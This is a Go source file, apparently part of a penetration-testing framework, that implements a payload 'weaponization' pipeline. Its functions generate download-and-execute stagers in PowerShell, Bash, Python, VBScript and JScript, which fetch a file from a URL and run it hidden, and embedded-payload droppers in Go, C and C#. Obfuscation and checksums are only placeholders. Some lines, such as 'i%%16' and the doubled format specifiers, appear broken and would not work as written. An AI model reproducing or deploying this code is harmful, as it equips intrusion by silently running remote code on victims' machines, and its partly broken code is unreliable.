package compiler

import (
	"context"
	"fmt"
	"os"
	"path/filepath"

	"github.com/vxcontrol/pentagi/backend/pkg/models"
)

// Weaponizer handles the weaponization pipeline
type Weaponizer struct {
	compiler   *Compiler
	outputDir  string
}

// WeaponizerConfig contains weaponizer configuration
type WeaponizerConfig struct {
	Compiler  *Compiler
	OutputDir string
}

// NewWeaponizer creates a new weaponizer instance
func NewWeaponizer(cfg WeaponizerConfig) (*Weaponizer, error) {
	if cfg.Compiler == nil {
		return nil, fmt.Errorf("compiler is required")
	}

	if cfg.OutputDir == "" {
		cfg.OutputDir = "/tmp/pentagi-weaponizer"
	}

	os.MkdirAll(cfg.OutputDir, 0755)

	return &Weaponizer{
		compiler:  cfg.Compiler,
		outputDir: cfg.OutputDir,
	}, nil
}

// WeaponizeRequest contains parameters for weaponization
type WeaponizeRequest struct {
	PayloadID         string
	Code              string
	Language          models.Language
	Target            models.Target
	ObfuscationLevel  models.ObfuscationLevel
	EvasionTags       []models.EvasionTag
	CompileOptions    *CompileOptions
	PackagingConfig   map[string]string
	DeliveryMethod    string // http, smb, dns, etc.
}

// WeaponizeResult contains the result of weaponization
type WeaponizeResult struct {
	PayloadID       string
	SourceCode      string
	ObfuscatedCode  string
	BinaryPath      string
	PackagePath     string
	DeliveryURL     string
	Checksums       map[string]string
	Size            int64
	Success         bool
	Error           string
}

// Weaponize runs the full weaponization pipeline
func (w *Weaponizer) Weaponize(ctx context.Context, req WeaponizeRequest) (*WeaponizeResult, error) {
	result := &WeaponizeResult{
		PayloadID: req.PayloadID,
		Checksums: make(map[string]string),
	}

	// Stage 1: Source code preparation
	sourceCode := req.Code
	result.SourceCode = sourceCode

	// Stage 2: Obfuscation (if requested)
	obfuscatedCode := sourceCode
	if req.ObfuscationLevel != models.ObfuscationNone {
		// Obfuscation would be applied here
		// For now, just copy the source
		obfuscatedCode = sourceCode
	}
	result.ObfuscatedCode = obfuscatedCode

	// Stage 3: Compilation
	codeToCompile := obfuscatedCode
	if codeToCompile == "" {
		codeToCompile = sourceCode
	}

	binaryPath, err := w.compiler.Compile(ctx, codeToCompile, req.Target, req.CompileOptions)
	if err != nil {
		result.Success = false
		result.Error = fmt.Sprintf("compilation failed: %v", err)
		return result, err
	}

	result.BinaryPath = binaryPath

	// Calculate checksums
	checksums, err := w.calculateChecksums(binaryPath)
	if err != nil {
		// Log but don't fail
		fmt.Printf("Warning: checksum calculation failed: %v\n", err)
	}
	result.Checksums = checksums

	// Get file size
	info, err := os.Stat(binaryPath)
	if err == nil {
		result.Size = info.Size()
	}

	// Stage 4: Packaging
	packagePath, err := w.compiler.PackagePayload(binaryPath, req.PackagingConfig)
	if err != nil {
		// Log but don't fail - binary is still usable
		fmt.Printf("Warning: packaging failed: %v\n", err)
	} else {
		result.PackagePath = packagePath
	}

	// Stage 5: Delivery preparation
	deliveryURL, err := w.prepareDelivery(ctx, result, req.DeliveryMethod)
	if err != nil {
		// Log but don't fail
		fmt.Printf("Warning: delivery preparation failed: %v\n", err)
	}
	result.DeliveryURL = deliveryURL

	result.Success = true
	return result, nil
}

// calculateChecksums calculates various checksums for a file
func (w *Weaponizer) calculateChecksums(filePath string) (map[string]string, error) {
	// This would calculate MD5, SHA1, SHA256 checksums
	// Placeholder implementation
	return map[string]string{
		"md5":    "placeholder",
		"sha1":   "placeholder",
		"sha256": "placeholder",
	}, nil
}

// prepareDelivery prepares the payload for delivery
func (w *Weaponizer) prepareDelivery(ctx context.Context, result *WeaponizeResult, method string) (string, error) {
	switch method {
	case "http", "https":
		return w.prepareHTTPDelivery(ctx, result)
	case "smb":
		return w.prepareSMBDelivery(ctx, result)
	case "dns":
		return w.prepareDNSDelivery(ctx, result)
	default:
		return "", fmt.Errorf("unsupported delivery method: %s", method)
	}
}

// prepareHTTPDelivery prepares HTTP-based delivery
func (w *Weaponizer) prepareHTTPDelivery(ctx context.Context, result *WeaponizeResult) (string, error) {
	// This would set up an HTTP server or CDN for payload delivery
	// Placeholder implementation
	return fmt.Sprintf("https://cdn.pentagi.local/%s", filepath.Base(result.PackagePath)), nil
}

// prepareSMBDelivery prepares SMB-based delivery
func (w *Weaponizer) prepareSMBDelivery(ctx context.Context, result *WeaponizeResult) (string, error) {
	// This would set up an SMB share
	return fmt.Sprintf("\\\\pentagi.local\\payloads\\%s", filepath.Base(result.PackagePath)), nil
}

// prepareDNSDelivery prepares DNS-based delivery
func (w *Weaponizer) prepareDNSDelivery(ctx context.Context, result *WeaponizeResult) (string, error) {
	// This would set up DNS tunneling for payload delivery
	return "", fmt.Errorf("DNS delivery not yet implemented")
}

// StagerGenerator generates stager payloads
type StagerGenerator struct {
	baseURL string
}

// NewStagerGenerator creates a new stager generator
func NewStagerGenerator(baseURL string) *StagerGenerator {
	return &StagerGenerator{baseURL: baseURL}
}

// GeneratePowerShellStager generates a PowerShell stager
func (g *StagerGenerator) GeneratePowerShellStager(payloadURL string) string {
	return fmt.Sprintf(`$url = "%s"
$output = "$env:TEMP\payload.exe"
Invoke-WebRequest -Uri $url -OutFile $output
Start-Process -FilePath $output -WindowStyle Hidden`, payloadURL)
}

// GenerateBashStager generates a Bash stager
func (g *StagerGenerator) GenerateBashStager(payloadURL string) string {
	return fmt.Sprintf(`#!/bin/bash
URL="%s"
OUTPUT="/tmp/payload"
curl -s -o "$OUTPUT" "$URL"
chmod +x "$OUTPUT"
"$OUTPUT" &`, payloadURL)
}

// GeneratePythonStager generates a Python stager
func (g *StagerGenerator) GeneratePythonStager(payloadURL string) string {
	return fmt.Sprintf(`#!/usr/bin/env python3
import urllib.request
import os
import subprocess

url = "%s"
output = "/tmp/payload"

urllib.request.urlretrieve(url, output)
os.chmod(output, 0o755)
subprocess.Popen([output], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
`, payloadURL)
}

// GenerateVBSStager generates a VBScript stager
func (g *StagerGenerator) GenerateVBSStager(payloadURL string) string {
	return fmt.Sprintf(`Set objXMLHTTP = CreateObject("MSXML2.XMLHTTP")
objXMLHTTP.open "GET", "%s", False
objXMLHTTP.send

If objXMLHTTP.Status = 200 Then
    Set objADOStream = CreateObject("ADODB.Stream")
    objADOStream.Open
    objADOStream.Type = 1
    objADOStream.Write objXMLHTTP.ResponseBody
    objADOStream.Position = 0
    objADOStream.SaveToFile "%%TEMP%%\payload.exe"
    objADOStream.Close
    Set objShell = CreateObject("WScript.Shell")
    objShell.Run "%%TEMP%%\payload.exe", 0, False
End If`, payloadURL)
}

// GenerateJScriptStager generates a JScript stager
func (g *StagerGenerator) GenerateJScriptStager(payloadURL string) string {
	return fmt.Sprintf(`var xhr = new ActiveXObject("MSXML2.XMLHTTP");
xhr.open("GET", "%s", false);
xhr.send();

if (xhr.status === 200) {
    var stream = new ActiveXObject("ADODB.Stream");
    stream.Open();
    stream.Type = 1;
    stream.Write(xhr.ResponseBody);
    stream.Position = 0;
    stream.SaveToFile("%%TEMP%%\\payload.exe");
    stream.Close();
    
    var shell = new ActiveXObject("WScript.Shell");
    shell.Run("%%TEMP%%\\payload.exe", 0, false);
}`, payloadURL)
}

// DropperGenerator generates dropper payloads
type DropperGenerator struct{}

// NewDropperGenerator creates a new dropper generator
func NewDropperGenerator() *DropperGenerator {
	return &DropperGenerator{}
}

// GenerateEmbeddedDropper generates a dropper with embedded payload
func (g *DropperGenerator) GenerateEmbeddedDropper(payload []byte, language models.Language, target models.Target) (string, error) {
	switch language {
	case models.LanguageGo:
		return g.generateGoEmbeddedDropper(payload)
	case models.LanguageC:
		return g.generateCEmbeddedDropper(payload)
	case models.LanguageCSharp:
		return g.generateCSharpEmbeddedDropper(payload)
	default:
		return "", fmt.Errorf("unsupported language for dropper: %s", language)
	}
}

// generateGoEmbeddedDropper generates a Go dropper with embedded payload
func (g *DropperGenerator) generateGoEmbeddedDropper(payload []byte) (string, error) {
	payloadHex := fmt.Sprintf("%x", payload)

	code := fmt.Sprintf(`package main

import (
	"encoding/hex"
	"io/ioutil"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
)

var embeddedPayload = "%s"

func main() {
	// Decode payload
	payload, _ := hex.DecodeString(embeddedPayload)
	
	// Determine output path
	var outputPath string
	if runtime.GOOS == "windows" {
		outputPath = filepath.Join(os.Getenv("TEMP"), "payload.exe")
	} else {
		outputPath = "/tmp/payload"
	}
	
	// Write payload to disk
	ioutil.WriteFile(outputPath, payload, 0755)
	
	// Execute payload
	cmd := exec.Command(outputPath)
	cmd.Start()
}
`, payloadHex)

	return code, nil
}

// generateCEmbeddedDropper generates a C dropper with embedded payload
func (g *DropperGenerator) generateCEmbeddedDropper(payload []byte) (string, error) {
	// Convert payload to C array
	var arrayDef string
	for i, b := range payload {
		if i%%16 == 0 {
			arrayDef += "\n    "
		}
		arrayDef += fmt.Sprintf("0x%%02x, ", b)
	}

	code := fmt.Sprintf(`#include <stdio.h>
#include <stdlib.h>
#include <string.h>

unsigned char payload[] = {%s
};

int main() {
    char *output_path = "/tmp/payload";
    FILE *f = fopen(output_path, "wb");
    if (f == NULL) return 1;
    
    fwrite(payload, 1, sizeof(payload), f);
    fclose(f);
    
    chmod(output_path, 0755);
    
    // Execute in background
    char cmd[256];
    snprintf(cmd, sizeof(cmd), "%%s &", output_path);
    system(cmd);
    
    return 0;
}
`, arrayDef)

	return code, nil
}

// generateCSharpEmbeddedDropper generates a C# dropper with embedded payload
func (g *DropperGenerator) generateCSharpEmbeddedDropper(payload []byte) (string, error) {
	// Convert payload to C# byte array
	var arrayDef string
	for i, b := range payload {
		if i > 0 {
			arrayDef += ", "
		}
		arrayDef += fmt.Sprintf("0x%%02x", b)
	}

	code := fmt.Sprintf(`using System;
using System.IO;
using System.Diagnostics;

class Program {
    static byte[] payload = new byte[] { %s };
    
    static void Main() {
        string outputPath = Path.Combine(Path.GetTempPath(), "payload.exe");
        File.WriteAllBytes(outputPath, payload);
        
        ProcessStartInfo psi = new ProcessStartInfo(outputPath);
        psi.WindowStyle = ProcessWindowStyle.Hidden;
        psi.CreateNoWindow = true;
        Process.Start(psi);
    }
}
`, arrayDef)

	return code, nil
}
